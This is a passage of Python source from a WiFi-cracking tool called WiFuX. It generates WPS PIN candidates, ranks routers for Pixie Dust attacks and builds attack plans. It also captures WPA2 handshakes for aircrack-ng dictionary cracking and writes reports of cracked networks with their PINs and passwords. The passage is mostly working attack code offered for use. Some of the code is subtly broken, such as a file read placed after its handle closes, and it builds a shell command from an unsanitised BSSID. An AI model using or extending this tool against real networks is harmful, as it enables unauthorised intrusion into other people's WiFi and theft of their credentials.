        ratings_count = {}
        for rinfo in pixie_routers.values():
            r = rinfo.get('pixie_dust_rating', 'MEDIUM')
            ratings_count[r] = ratings_count.get(r, 0) + 1
        print(f'\n{yellow}{'============================================================'}{reset}')
        print(f'{red}PIXIE DUST VULNERABLE ROUTERS — WiFuX DATABASE{reset}')
        print(f'{yellow}{'============================================================'}{reset}')
        print(f'\n{info} Total Pixie Dust vulnerable vendors: {len(pixie_routers)}')
        for r, c in sorted(ratings_count.items()):
            clr = red if r == 'CRITICAL' else yellow if r == 'HIGH' else cyan
            print(f'  {clr}[{r}]{reset}: {c} ' + tr('vendor', 'vendors'))
        print()
        for rating in ('CRITICAL', 'HIGH', 'MEDIUM', 'LOW'):
            routers_by_rating = self.get_pixie_dust_by_rating(rating)
            if not routers_by_rating:
                continue
            clr = red if rating == 'CRITICAL' else yellow if rating == 'HIGH' else cyan
            print(f'{clr}[{rating}]{reset} ({len(routers_by_rating)} ' + tr('vendor', 'vendors') + ')')
            for vendor, rinfo in routers_by_rating.items():
                print(f'  {green}→ {vendor}{reset}')
                for model in rinfo['models']:
                    print(f'      • {model}')
            print()
            continue
        print(f'{yellow}{'============================================================'}{reset}\n')


class PINAlgorithms:
    '''Standard WPS PIN utility — checksum calculation, validation, basic generation'''

    @staticmethod
    def calculate_checksum(pin_str):
        try:
            pin = int(str(pin_str)[:7])
            accum = 0
            while pin:
                accum += 3 * (pin % 10)
                pin = pin // 10
                accum += pin % 10
                pin = pin // 10
            return (10 - accum % 10) % 10
        except Exception:
            return 0

    @staticmethod
    def validate_pin(pin_str):
        if not pin_str or len(str(pin_str)) != 8:
            return False
        try:
            expected = PINAlgorithms.calculate_checksum(pin_str)
            actual = int(str(pin_str)[7])
            return expected == actual
        except Exception:
            return False

    @staticmethod
    def generate_pins(bssid=None):
        pins = []
        defaults = ['12345670', '11111111', '00000000', '12341234', '88888888']
        if bssid:
            try:
                mac = bssid.replace(':', '').lower()
                for algo in mac[-7:-1], mac[-5:-1] + '00', mac[-3:] + mac[-7:-4]:
                    if len(algo) >= 7:
                        p = algo[:7]
                        c = PINAlgorithms.calculate_checksum(p)
                        pins.append(p + str(c))
            except Exception:
                pass
        pins.extend(defaults)
        return list(dict.fromkeys(pins))


class AdvancedPINAlgorithms:
    '''Advanced WPS PIN generation — manufacturer defaults, MAC patterns, intelligent ordering'''

    @staticmethod
    def generate_manufacturer_pins(vendor):
        router_db = RouterModels()
        pins = router_db.get_default_pins(vendor)
        if pins:
            return pins
        return ['12345670', '00000000', '11111111', '88888888']

    @staticmethod
    def generate_mac_based_pins(bssid):
        pins = []
        try:
            mac = bssid.replace(':', '').lower()
            patterns = [mac[-6:] + '00', mac[:6] + '00', (mac[:2] + mac[2:4] + mac[4:6])[:7]]
            for i in range(0, min(len(mac) - 6, 3)):
                chunk = mac[i * 2:(i + 4) * 2][:7]
                if len(chunk) == 7:
                    patterns.append(chunk)
            for p in patterns:
                if len(p) >= 7:
                    pin7 = p[:7]
                    c = PINAlgorithms.calculate_checksum(pin7)
                    candidate = pin7 + str(c)
                    if PINAlgorithms.validate_pin(candidate):
                        pins.append(candidate)
        except Exception:
            pass
        return list(dict.fromkeys(pins))

    @staticmethod
    def generate_sequential_pins(start_pin='1000000', count=100):
        pins = []
        try:
            start = int(str(start_pin)[:7])
            for i in range(count):
                num = start + i
                if num < 10000000:
                    p = str(num).zfill(7)
                    c = PINAlgorithms.calculate_checksum(p)
                    pins.append(p + str(c))
        except Exception:
            pass
        return pins

    @staticmethod
    def generate_intelligent_pins(bssid, vendor, essid=''):
        all_pins = []
        seen = set()
        def add(p):
            if p and p not in seen:
                all_pins.append(p)
                seen.add(p)

        for p in AdvancedPINAlgorithms.generate_manufacturer_pins(vendor):
            add(p)
        if bssid:
            for p in AdvancedPINAlgorithms.generate_mac_based_pins(bssid):
                add(p)
        if essid:
            try:
                numeric = ''.join((c for c in essid if c.isdigit()))
                if len(numeric) >= 7:
                    p7 = numeric[:7]
                    c = PINAlgorithms.calculate_checksum(p7)
                    add(p7 + str(c))
            except Exception:
                pass
        for p in ('12345670', '11111111', '00000000', '88888888', '99999999'):
            add(p)
        return all_pins


class VulnerabilityScanner:
    '''Network vulnerability check — vuln list file, vendor-based detection'''

    def __init__(self, vuln_list_file=None):
        self.vulnerable_devices = []
        if vuln_list_file and os.path.exists(vuln_list_file):
            self._load_list(vuln_list_file)

    def _load_list(self, filepath):
        try:
            with open(filepath, 'r', encoding='utf-8') as f:
                pass
        except Exception as e:
            print(f'{warn} Failed to load vuln list: {e}')
            return
        self.vulnerable_devices = [line.strip().upper() for line in f if line.strip()]
        try:
            pass
        except Exception as e:
            print(f'{warn} Failed to load vuln list: {e}')
            return

    def check_vulnerability(self, bssid, vendor=''):
        if not bssid:
            return False
        bssid_upper = bssid.upper()
        bssid_clean = bssid_upper.replace(':', '')
        vendor_upper = vendor.upper() if vendor else ''
        for entry in self.vulnerable_devices:
            entry_clean = entry.replace(':', '')
            if not bssid_clean.startswith(entry_clean):
                if not vendor_upper:
                    continue
                if not vendor_upper in entry:
                    continue
            return True
        return False

    def get_vulnerability_info(self, vuln_type):
        info_map = {'pixie_dust': 'Pixie Dust — WPS Enrollee Nonce  offline PIN recovery', 'brute_force': 'Online WPS PIN brute-force (max ~11000 combinations)', 'pin_generation': 'Predictable PIN generation algorithm (MAC-based)', 'weak_prng': 'Weak PRNG in WPS implementation', 'default_pin': 'Factory default WPS PIN not changed'}
        return info_map.get(vuln_type, 'Unknown vulnerability type')

    def scan_networks(self, networks, router_db=None):
        if router_db is None:
            router_db = RouterModels()
        items = networks.values() if isinstance(networks, dict) else networks
        for network in items:
            bssid = network.get('BSSID', '')
            essid = network.get('ESSID', '')
            model = network.get('Model', '')
            device_name = network.get('Device name', '')
            vendor = router_db.detect(essid, device_name, model)
            network['vendor'] = vendor
            network['vuln_list_hit'] = self.check_vulnerability(bssid, vendor or '')
            if vendor:
                network['vulnerabilities'] = router_db.get_vulnerabilities(vendor)
                network['pixie_dust_rating'] = router_db.get_pixie_dust_rating(vendor)
            else:
                network['vulnerabilities'] = []
                network['pixie_dust_rating'] = 'UNKNOWN'
        return networks


class NetworkManager:
    '''NetworkManager (nmcli) integration — WiFi operations via NM'''

    @staticmethod
    def is_available():
        try:
            subprocess.run(['nmcli', '--version'], capture_output=True, timeout=2)
            return True
        except (FileNotFoundError, subprocess.TimeoutExpired):
            return False

    @staticmethod
    def get_active_connections():
        try:
            result = subprocess.run(['nmcli', 'connection', 'show', '--active'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                return result.stdout.strip().split('\n')
            return []
        except Exception as e:
            print(f'{warn} NM get connections failed: {e}')
            return []

    @staticmethod
    def disconnect(interface):
        try:
            subprocess.run(['nmcli', 'device', 'disconnect', interface], capture_output=True, timeout=5)
            print(f'{ok} Disconnected {interface} via NetworkManager')
            return True
        except Exception as e:
            print(f'{warn} NM disconnect failed: {e}')
            return False

    @staticmethod
    def connect_to_network(ssid, password):
        try:
            result = subprocess.run(['nmcli', 'device', 'wifi', 'connect', ssid, 'password', password], capture_output=True, text=True, timeout=15)
            if result.returncode == 0:
                print(f'{ok} Connected to {ssid} via NetworkManager')
                return True
        except Exception as e:
            print(f'{warn} NM connect error: {e}')
            return False
        try:
            print(f'{warn} NM connect failed: {result.stderr.strip()}')
            return False
        except Exception as e:
            print(f'{warn} NM connect error: {e}')
            return False

    @staticmethod
    def set_managed(interface, managed=True):
        state = 'yes' if managed else 'no'
        try:
            subprocess.run(['nmcli', 'device', 'set', interface, 'managed', state], capture_output=True, timeout=5)
            return True
        except Exception:
            return False


class UnifiedRouterPentest:
    ATTACK_METHODS = {'pixie_dust': {'name': 'Pixie Dust Attack', 'tool': 'pixiewps', 'flag': '-K', 'time_est': '< 30s', 'success_rate': 'HIGH', 'description': 'WPS Enrollee Nonce  offline PIN recovery — fastest attack', 'requires': ['pixiewps']}, 'bruteforce': {'name': 'WPS PIN Bruteforce', 'tool': 'wpa_supplicant', 'flag': '-B', 'time_est': '15–90 min', 'success_rate': 'VERY HIGH', 'description': 'Online WPS PIN brute-force — max ~11000 combinations', 'requires': ['wpa_supplicant']}, 'default_pin': {'name': 'Default PIN Attempt', 'tool': 'wpa_supplicant', 'flag': '-p PIN', 'time_est': '< 1 min', 'success_rate': 'MEDIUM', 'description': 'Manufacturer default PINs — quick first try', 'requires': ['wpa_supplicant']}, 'wpa2_dict': {'name': 'WPA2 Dictionary Attack', 'tool': 'aircrack-ng', 'flag': None, 'time_est': '2 min – hours', 'success_rate': 'LOW–MEDIUM', 'description': 'WPA2 handshake capture + wordlist crack', 'requires': ['airodump-ng', 'aircrack-ng']}}
    PIXIE_RATING_SCORE = {'CRITICAL': 95, 'HIGH': 80, 'MEDIUM': 55, 'LOW': 20, 'UNKNOWN': 10}
    def __init__(self, interface, aggressive_mode=False, vuln_list_file=None):
        self.interface = interface
        self.aggressive_mode = aggressive_mode
        self.router_db = RouterModels()
        self.vuln_scanner = VulnerabilityScanner(vuln_list_file)

    def scan_and_identify(self, bssid, essid, device_name='', security_type='WPA2'):
        vendor, matched_model = self.router_db.detect_router(bssid, essid, device_name)
        vulnerabilities = []
        print(f'\n{info} Scanning {yellow}{essid}{reset} ({bssid}) for vulnerabilities…')
        if vendor:
            model_str = f' {matched_model}' if matched_model else ''
            print(f'{ok} Router identified: {yellow}{vendor}{model_str}{reset}')
            vulns = self.router_db.get_vulnerabilities(vendor)
            for v in vulns:
                vulnerabilities.append({'type': v, 'vendor': vendor, 'exploitable': True})
            if vulns:
                print(f'{ok} Known vulnerabilities: {', '.join(vulns)}')
            rating = self.router_db.get_pixie_dust_rating(vendor)
            clr = red if rating == 'CRITICAL' else yellow if rating == 'HIGH' else cyan
            if rating not in ('LOW', 'UNKNOWN'):
                print(f'{warn} Pixie Dust rating: {clr}{rating}{reset}')
        else:
            print(f'{info} Vendor not identified — generic attack plan will be used')
        if security_type == 'Open':
            vulnerabilities.append({'type': 'Open Network', 'vendor': 'Generic', 'exploitable': True})
            print(f'{ok} Network is OPEN (no encryption)')
        return vulnerabilities, vendor

    def generate_attack_plan(self, vulnerabilities, vendor, bssid, essid):
        plan = {'primary': [], 'secondary': [], 'skip': [], 'tools_needed': set(), 'estimated_total_time': '', 'recommended_first': ''}
        vendor_info = self.router_db.MODELS.get(vendor, {}) if vendor else {}
        pixie_rating = vendor_info.get('pixie_dust_rating', 'UNKNOWN')
        pixie_score = self.PIXIE_RATING_SCORE.get(pixie_rating, 10)
        has_pixie = vendor_info.get('pixie_dust', False)
        has_weak_wps = vendor_info.get('weak_wps', False)
        has_brute = vendor_info.get('brute_force', True)
        default_pins = vendor_info.get('default_pins', [])
        if not has_pixie:
            if any(('Pixie Dust' in v.get('type', '') for v in vulnerabilities)):
                pass
        entry = dict(self.ATTACK_METHODS['pixie_dust'])
        entry['pixie_score'] = pixie_score
        entry['note'] = f'Pixie Dust rating: {pixie_rating}'
        if pixie_score >= 70:
            plan['primary'].append(entry)
        else:
            plan['secondary'].append(entry)
        plan['tools_needed'].add('pixiewps')
        if default_pins:
            entry = dict(self.ATTACK_METHODS['default_pin'])
            entry['pins'] = default_pins[:5]
            entry['note'] = f'{len(default_pins)} known default PINs for {vendor or 'this vendor'}'
            if pixie_score < 70:
                plan['primary'].insert(0, entry)
            else:
                plan['secondary'].append(entry)
            plan['tools_needed'].add('wpa_supplicant')
        if not has_brute and not has_weak_wps:
            if any(('Weak WPS' in v.get('type', '') for v in vulnerabilities)):
                pass
        entry = dict(self.ATTACK_METHODS['bruteforce'])
        if has_weak_wps:
            entry['note'] = 'Weak WPS implementation — bruteforce highly likely to succeed'
        else:
            entry['note'] = 'Standard WPS bruteforce'
        plan['secondary'].append(entry)
        plan['tools_needed'].add('wpa_supplicant')
        if any(('WPA' in v.get('type', '') for v in vulnerabilities)):
            entry = dict(self.ATTACK_METHODS['wpa2_dict'])
            entry['note'] = 'Requires handshake capture — use only if WPS attacks fail'
            plan['skip'].append(entry)
            plan['tools_needed'].update(['airodump-ng', 'aircrack-ng'])
        if not plan['primary'] and not plan['secondary']:
            entry = dict(self.ATTACK_METHODS['default_pin'])
            entry['note'] = 'No vendor-specific info — try common defaults first'
            plan['primary'].append(entry)
            bf = dict(self.ATTACK_METHODS['bruteforce'])
            bf['note'] = 'Generic bruteforce — may take longer without vendor optimization'
            plan['secondary'].append(bf)
            plan['tools_needed'].add('wpa_supplicant')
        if plan['primary']:
            plan['recommended_first'] = plan['primary'][0]['name']
            plan['estimated_total_time'] = plan['primary'][0]['time_est']
            return plan
        if plan['secondary']:
            plan['recommended_first'] = plan['secondary'][0]['name']
        return plan

    def display_summary(self, bssid, essid, vendor, vulnerabilities, plan):
        print(f'\n{green}{'──────────────────────────────────────────────────────────────'}{reset}')
        print(f'{yellow}  WiFuX — Attack Plan Summary{reset}')
        print(f'{green}{'──────────────────────────────────────────────────────────────'}{reset}')
        print(f'{info} Target  : {yellow}{essid}{reset}  ({cyan}{bssid}{reset})')
        print(f'{info} Vendor  : {yellow}{vendor or 'Unknown'}{reset}')
        if vulnerabilities:
            print(f'{info} Vulns   : {len(vulnerabilities)} detected')
            for i, v in enumerate(vulnerabilities, 1):
                print(f'    {green}✔{reset} {v['type']}')
        else:
            print(f'{warn} No known vulnerabilities detected')
        if plan['primary']:
            print(f'\n{green}  ▶ PRIMARY attacks (try these first):{reset}')
            for a in plan['primary']:
                rate_clr = green if a['success_rate'] in ('HIGH', 'VERY HIGH') else yellow
                print(f'    {green}[1]{reset} {white}{a['name']}{reset}')
                print(f'        Tool       : {cyan}{a['tool']}{reset}  ({a['flag'] or 'see docs'})')
                print(f'        Time est.  : {a['time_est']}')
                print(f'        Success    : {rate_clr}{a['success_rate']}{reset}')
                if a.get('note'):
                    print(f'        Note       : {a['note']}')
                if not a.get('pins'):
                    continue
                print(f'        Default PINs: {', '.join(a['pins'])}')
                continue
        if plan['secondary']:
            print(f'\n{yellow}  ▶ SECONDARY attacks (fallback):{reset}')
            for i, a in enumerate(plan['secondary'], 1):
                print(f'    {yellow}[{i}]{reset} {a['name']}  ~{a['time_est']}  |  {a.get('note', '')[:55]}')
        if plan['tools_needed']:
            tools_str = '  '.join((f'{cyan}{t}{reset}' for t in sorted(plan['tools_needed'])))
            print(f'\n{info} Tools needed: {tools_str}')
        if plan['recommended_first']:
            print(f'\n{ok} {green}Recommended first step:{reset} {white}{plan['recommended_first']}{reset}')
        print(f'{green}{'──────────────────────────────────────────────────────────────'}{reset}\n')

    def get_candidate_pins(self, vendor, bssid, essid):
        return AdvancedPINAlgorithms.generate_intelligent_pins(bssid, vendor or '', essid)

    def run(self, bssid, essid, device_name='', security_type='WPA2'):
        vulns, vendor = self.scan_and_identify(bssid, essid, device_name, security_type)
        plan = self.generate_attack_plan(vulns, vendor, bssid, essid)
        self.display_summary(bssid, essid, vendor, vulns, plan)
        pins = self.get_candidate_pins(vendor, bssid, essid)
        if pins:
            print(f'{info} Generated {len(pins)} candidate PINs for this target')
            print(f'{info} Top 5: {', '.join(pins[:5])}')
        return {'bssid': bssid, 'essid': essid, 'vendor': vendor, 'vulnerabilities': vulns, 'attack_plan': plan, 'candidate_pins': pins}


class RFKill:
    @staticmethod
    def unblock():
        try:
            result = subprocess.run(['rfkill', 'unblock', 'wifi'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                print(f'{ok} rfkill: WiFi unblocked')
                return True
        except FileNotFoundError:
            print(f'{warn} rfkill tool not found — skipping')
            return False
        except Exception as e:
            print(f'{err} rfkill error: {e}')
            return False
        try:
            print(f'{warn} rfkill unblock failed: {result.stderr.strip()}')
            return False
        except FileNotFoundError:
            print(f'{warn} rfkill tool not found — skipping')
            return False
        except Exception as e:
            print(f'{err} rfkill error: {e}')
            return False

    @staticmethod
    def block():
        try:
            subprocess.run(['rfkill', 'block', 'wifi'], capture_output=True, timeout=5)
            return True
        except Exception:
            return False

    @staticmethod
    def status():
        try:
            result = subprocess.run(['rfkill', 'list', 'wifi'], capture_output=True, text=True, timeout=5)
            return result.stdout.strip()
        except Exception:
            return

    @staticmethod
    def is_blocked():
        status = RFKill.status()
        if status and 'Soft blocked: yes' in status:
            return True
        return False


class ReportGenerator:
    def __init__(self, output_dir='reports'):
        self.output_dir = output_dir
        os.makedirs(output_dir, exist_ok=True)

    def save_json(self, results, filename=None):
        if not filename:
            filename = 'wifux_report_{}.json'.format(datetime.now().strftime('%Y%m%d_%H%M%S'))
        fpath = os.path.join(self.output_dir, filename)
        try:
            with open(fpath, 'w', encoding='utf-8') as f:
                json.dump(results, f, indent=2, ensure_ascii=False, default=str)
            print(f'{ok} JSON report saved: {fpath}')
        except Exception as e:
            print(f'{err} JSON report error: {e}')
            return
        return fpath

    def save_txt(self, results, filename=None):
        if not filename:
            filename = 'wifux_report_{}.txt'.format(datetime.now().strftime('%Y%m%d_%H%M%S'))
        fpath = os.path.join(self.output_dir, filename)
        try:
            with open(fpath, 'w', encoding='utf-8') as f:
                f.write(_localize('WiFuX Report — {}\n'.format(datetime.now().strftime('%d/%m/%y %H:%M:%S'))))
                f.write('==================================================\n\n')
                if isinstance(results, list):
                    for r in results:
                        for k, v in r.items():
                            f.write('{}: {}\n'.format(k, v))
                        f.write('\n')
                else:
                    for k, v in results.items():
                        f.write('{}: {}\n'.format(k, v))
            print(f'{ok} TXT report saved: {fpath}')
        except Exception as e:
            print(f'{err} TXT report error: {e}')
            return
        return fpath

    def save_csv(self, results_list, filename=None):
        if not filename:
            filename = 'wifux_report_{}.csv'.format(datetime.now().strftime('%Y%m%d_%H%M%S'))
        fpath = os.path.join(self.output_dir, filename)
        try:
            if not results_list:
                return
            fieldnames = list(results_list[0].keys())
            with open(fpath, 'w', newline='', encoding='utf-8') as f:
                writer = csv.DictWriter(f, fieldnames=fieldnames)
                writer.writeheader()
                writer.writerows(results_list)
            print(f'{ok} CSV report saved: {fpath}')
        except Exception as e:
            print(f'{err} CSV report error: {e}')
            return
        return fpath


class AdvancedReportGenerator:
    def __init__(self, output_dir='reports'):
        self.output_dir = output_dir
        os.makedirs(output_dir, exist_ok=True)

    def generate_html(self, cracked_list, filename=None):
        '''
cracked_list: list of dicts with keys:
    bssid, essid, pin, psk, date (optional), signal (optional)
'''

        if not filename:
            filename = 'wifux_report_{}.html'.format(datetime.now().strftime('%Y%m%d_%H%M%S'))
        fpath = os.path.join(self.output_dir, filename)
        total = len(cracked_list)
        generated = datetime.now().strftime('%d/%m/%y %H:%M:%S')
        rows_html = ''
        for entry in cracked_list:
            rows_html += '\n            <tr>\n                <td>{bssid}</td>\n                <td>{essid}</td>\n                <td class="pin">{pin}</td>\n                <td class="psk">{psk}</td>\n                <td>{date}</td>\n            </tr>'.format(bssid=entry.get('bssid', 'N/A'), essid=entry.get('essid', 'N/A'), pin=entry.get('pin', 'N/A'), psk=entry.get('psk', 'N/A'), date=entry.get('date', 'N/A'))
        html = '<!DOCTYPE html>\n<html lang="en">\n<head>\n<meta charset="UTF-8">\n<meta name="viewport" content="width=device-width, initial-scale=1.0">\n<title>WiFuX Report</title>\n<style>\n  body {{ font-family: monospace; background: #0d0d0d; color: #e0e0e0; margin: 0; padding: 20px; }}\n  h1 {{ color: #00ff88; text-align: center; letter-spacing: 3px; }}\n  .subtitle {{ text-align: center; color: #888; margin-bottom: 30px; font-size: 13px; }}\n  .summary {{ display: flex; gap: 20px; justify-content: center; margin-bottom: 30px; }}\n  .card {{ background: #1a1a1a; border: 1px solid #333; border-radius: 8px;\n           padding: 15px 30px; text-align: center; }}\n  .card .num {{ font-size: 2em; color: #00ff88; font-weight: bold; }}\n  .card .label {{ color: #888; font-size: 12px; }}\n  table {{ width: 100%; border-collapse: collapse; background: #1a1a1a; border-radius: 8px; overflow: hidden; }}\n  th {{ background: #00ff88; color: #000; padding: 10px 14px; text-align: left; font-size: 13px; }}\n  td {{ padding: 9px 14px; border-bottom: 1px solid #2a2a2a; font-size: 13px; }}\n  tr:hover td {{ background: #222; }}\n  .pin {{ color: #ffcc00; font-weight: bold; }}\n  .psk {{ color: #88aaff; }}\n  .footer {{ text-align: center; color: #555; margin-top: 30px; font-size: 12px; }}\n</style>\n</head>\n<body>\n<h1>&#9889; WiFuX Premium Report</h1>\n<p class="subtitle">Generated: {generated} &nbsp;|&nbsp; Stay With GSMXTEAM &mdash; Premium</p>\n<div class="summary">\n  <div class="card"><div class="num">{total}</div><div class="label">Networks Cracked</div></div>\n</div>\n<table>\n  <thead>\n    <tr>\n      <th>BSSID</th><th>ESSID</th><th>WPS PIN</th><th>WPA PSK</th><th>Date</th>\n    </tr>\n  </thead>\n  <tbody>\n    {rows}\n  </tbody>\n</table>\n<p class="footer">WiFuX v3.5 &mdash; GsmXteaM77 &mdash; https://github.com/GsmXteaM77</p>\n</body>\n</html>'.format(generated=generated, total=total, rows=rows_html)
        try:
            with open(fpath, 'w', encoding='utf-8') as f:
                f.write(_localize(html))
            print(f'{ok} HTML report saved: {fpath}')
        except Exception as e:
            print(f'{err} HTML report error: {e}')
            return
        return fpath

    def generate_from_storage(self, storage_manager, filename=None):
        cracked_list = list(storage_manager.cracked_networks.values())
        if not cracked_list:
            print(f'{warn} No cracked networks found in storage')
            return
        return self.generate_html(cracked_list, filename)

    def generate_txt(self, cracked_list, filename=None, detailed=False):
        if not filename:
            filename = 'wifux_report_{}.txt'.format(datetime.now().strftime('%Y%m%d_%H%M%S'))
        fpath = os.path.join(self.output_dir, filename)
        generated = datetime.now().strftime('%d/%m/%y %H:%M:%S')
        try:
            with open(fpath, 'w', encoding='utf-8') as f:
                f.write(_localize('WiFuX Report — Stay With GSMXTEAM\n'))
                f.write(_localize('Generated : {}\n'.format(generated)))
                f.write(_localize('Networks  : {}\n'.format(len(cracked_list))))
                f.write('=======================================================\n\n')
                for entry in cracked_list:
                    f.write('{}\n'.format('-------------------------------------------------------'))
                    f.write('BSSID   : {}\n'.format(entry.get('bssid', 'N/A')))
                    f.write('ESSID   : {}\n'.format(entry.get('essid', 'N/A')))
                    f.write('WPS PIN : {}\n'.format(entry.get('pin', 'N/A')))
                    f.write('WPA PSK : {}\n'.format(entry.get('psk', entry.get('password', 'N/A'))))
                    f.write(_localize('Date    : {}\n'.format(entry.get('date', entry.get('timestamp', 'N/A')))))
                    if detailed:
                        src = entry.get('source', 'json')
                        f.write(_localize('Source  : {}\n'.format(src)))
                        if entry.get('signal'):
                            f.write(_localize('Signal  : {} dBm\n'.format(entry['signal'])))
                        if entry.get('channel'):
                            f.write(_localize('Channel : {}\n'.format(entry['channel'])))
                    f.write('\n')
                    continue
                f.write('=======================================================\n')
                f.write('WiFuX v3.5 — GsmXteaM77 — github.com/GsmXteaM77\n')
            print(f'{ok} TXT report saved: {fpath}')
        except Exception as e:
            print(f'{err} TXT report error: {e}')
            return
        return fpath

    def generate_csv_report(self, cracked_list, filename=None, detailed=False):
        if not filename:
            filename = 'wifux_report_{}.csv'.format(datetime.now().strftime('%Y%m%d_%H%M%S'))
        fpath = os.path.join(self.output_dir, filename)
        try:
            base_fields = [tr('Tanggal', 'Date'), 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK']
            extra_fields = [tr('Sumber', 'Source'), tr('Sinyal', 'Signal'), tr('Kanal', 'Channel')] if detailed else []
            fieldnames = base_fields + extra_fields
            with open(fpath, 'w', newline='', encoding='utf-8') as f:
                writer = csv.writer(f, delimiter=';', quoting=csv.QUOTE_ALL)
                writer.writerow(fieldnames)
                for entry in cracked_list:
                    row = [entry.get('date', entry.get('timestamp', '')), entry.get('bssid', ''), entry.get('essid', ''), entry.get('pin', ''), entry.get('psk', entry.get('password', ''))]
                    if detailed:
                        row += [entry.get('source', 'json'), entry.get('signal', ''), entry.get('channel', '')]
                    writer.writerow(row)
            print(f'{ok} CSV report saved: {fpath}')
        except Exception as e:
            print(f'{err} CSV report error: {e}')
            return
        return fpath

    def generate_json_report(self, cracked_list, filename=None, detailed=False):
        if not filename:
            filename = 'wifux_report_{}.json'.format(datetime.now().strftime('%Y%m%d_%H%M%S'))
        fpath = os.path.join(self.output_dir, filename)
        try:
            if detailed:
                data = cracked_list
            else:
                data = [{'bssid': e.get('bssid', ''), 'essid': e.get('essid', ''), 'pin': e.get('pin', ''), 'psk': e.get('psk', e.get('password', '')), 'date': e.get('date', e.get('timestamp', ''))} for e in cracked_list]
        except Exception as e:
            print(f'{err} JSON report error: {e}')
            return
        report = {'generated': datetime.now().isoformat(), 'tool': 'WiFuX v3.5 — GsmXteaM77', 'total': len(data), 'networks': data}
        with open(fpath, 'w', encoding='utf-8') as f:
            json.dump(report, f, indent=2, ensure_ascii=False, default=str)
        print(f'{ok} JSON report saved: {fpath}')
        return fpath


class WPA2Cracker:
    '''WPA2 handshake capture + aircrack-ng dictionary attack'''

    def __init__(self, interface, bssid, ssid):
        self.interface = interface
        self.bssid = bssid
        self.ssid = ssid
        self.handshake_file = None

    def _check_tools(self):
        missing = []
        for tool in ('airodump-ng', 'aircrack-ng'):
            result = subprocess.run(['which', tool], capture_output=True)
            if result.returncode != 0:
                missing.append(tool)
        return missing

    def capture_handshake(self, timeout=60, channel=6):
        missing = self._check_tools()
        if missing:
            print(f'{warn} WPA2 attack requires: {', '.join(missing)}')
            print(f'{warn} Install with: pkg install aircrack-ng (if available)')
            return False
        cap_file = '/tmp/wifux_cap'
        print(f'{info} Capturing WPA2 handshake for {self.ssid} ({self.bssid}), timeout: {timeout}s…')
        try:
            cmd = 'timeout {} airodump-ng -c {} --bssid {} -w {} {}'.format(timeout, channel, self.bssid, cap_file, self.interface)
            subprocess.run(cmd, shell=True, capture_output=True)
            cap_path = cap_file + '-01.cap'
            if os.path.exists(cap_path):
                self.handshake_file = cap_path
                print(f'{ok} Handshake capture file: {cap_path}')
                return True
        except Exception as e:
            print(f'{err} Capture error: {e}')
            return False
        try:
            print(f'{err} Handshake capture file not found')
            return False
        except Exception as e:
            print(f'{err} Capture error: {e}')
            return False

    def crack(self, wordlist_file, handshake_file=None):
        cap = handshake_file or self.handshake_file
        if not cap or not os.path.exists(cap):
            print(f'{warn} No handshake file. Run capture_handshake() first.')
            return
        if not os.path.exists(wordlist_file):
            print(f'{warn} Wordlist not found: {wordlist_file}')
            return
        missing = self._check_tools()
        if missing:
            print(f'{warn} Missing tools: {', '.join(missing)}')
            return
        print(f'{info} Starting WPA2 dictionary attack…')
        print(f'{info} Wordlist: {wordlist_file}')
        try:
            result = subprocess.run(['aircrack-ng', '-w', wordlist_file, cap], capture_output=True, text=True)
            if 'KEY FOUND' in result.stdout:
                for line in result.stdout.splitlines():
                    if not 'KEY FOUND' in line:
                        continue
                    password = line.split('[')[-1].split(']')[0].strip()
                    print(f'{ok} WPA2 password found: {password}')
                    return password
            print(f'{err} Password not found in wordlist')
        except Exception as e:
            print(f'{err} aircrack-ng error: {e}')
            return


class BruteforceStatus:
    def __init__(self):
        self.start_time = datetime.now().strftime('%d/%m/%y %H:%M:%S')
        self._start_ts = time.time()
        self.mask = ''
        self.last_attempt_time = time.time()
        self.attempts_times = collections.deque(maxlen=15)
        self.total_attempts = 0
        self.counter = 0
        self.statistics_period = 5
        import hashlib as _hl
        self.session_id = _hl.md5(str(time.time()).encode()).hexdigest()[:8]

    def display_status(self):
        if not self.attempts_times:
            return
        average_pin_time = statistics.mean(self.attempts_times)
        if len(self.mask) == 4:
            percentage = int(self.mask) / 11000 * 100
        else:
            percentage = (0.9090909090909091 + int(self.mask[4:]) / 11000) * 100
        elapsed = time.time() - self._start_ts
        if percentage > 0:
            eta_sec = elapsed / percentage * (100 - percentage)
            eta_min = eta_sec / 60
            eta_str = f'{eta_min:.1f} min'
        else:
            eta_str = '?'
        print(f'{info} Progress : {percentage:.2f}%  |  Speed : {average_pin_time:.2f}s/pin  |  Attempts : {self.total_attempts}  |  ETA : {eta_str}  |  Session : {self.session_id}')

    def registerAttempt(self, mask):
        self.mask = mask
        self.total_attempts += 1
        self.counter += 1
        current_time = time.time()
        self.attempts_times.append(current_time - self.last_attempt_time)
        self.last_attempt_time = current_time
        if self.counter == self.statistics_period:
            self.counter = 0
            self.display_status()

    def clear(self):
        self.__init__()


class Companion:
    '''Main application part'''

    def __init__(self, interface, print_debug=False, loop=False):
        self.interface = interface
        self.print_debug = print_debug
        self.loop = loop
        self.delay = 0
        self.lock_delay = 60
        self.ignore_locks = False
        self.max_attempts = 0
        self.fail_wait = 2
        self.recurring_delay = None
        self.mac_changer = False
        self.timeout = 10
        self.m57_timeout = 30.0
        self.nack_threshold = 3
        self._current_bssid = None
        self.attack_stats = {'attempts': 0, 'start_time': None, 'consecutive_failures': 0, 'consecutive_timeouts': 0, 'consecutive_nacks': 0, 'last_pin': None, 'lock_detected': False}
        self.tempdir = tempfile.mkdtemp()
        with tempfile.NamedTemporaryFile(mode='w', suffix='.conf', delete=False) as temp:
            temp.write('ctrl_interface={}\nctrl_interface_group=root\nupdate_config=1\n'.format(self.tempdir))
            self.tempconf = temp.name
        self.wpas_ctrl_path = f'{self.tempdir}/{interface}'
        self.__init_wpa_supplicant()
        with tempfile.NamedTemporaryFile(prefix='wifux_', suffix='.sock', delete=False) as sock_temp:
            self.res_socket_file = sock_temp.name
        if os.path.exists(self.res_socket_file):
            try:
                os.unlink(self.res_socket_file)
            except OSError:
                pass
        self.retsock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        try:
            self.retsock.bind(self.res_socket_file)
            self.retsock.settimeout(30)
        except OSError as e:
            self.retsock.close()
            raise RuntimeError(f'{warn} Socket bind failed: {e}. Try killing previous instances.')
        self.pixie_creds = PixiewpsData()
        self.connection_status = ConnectionStatus()
        user_home = str(pathlib.Path.home())
        self.sessions_dir = f'{user_home}/.WiFuX/sessions/'
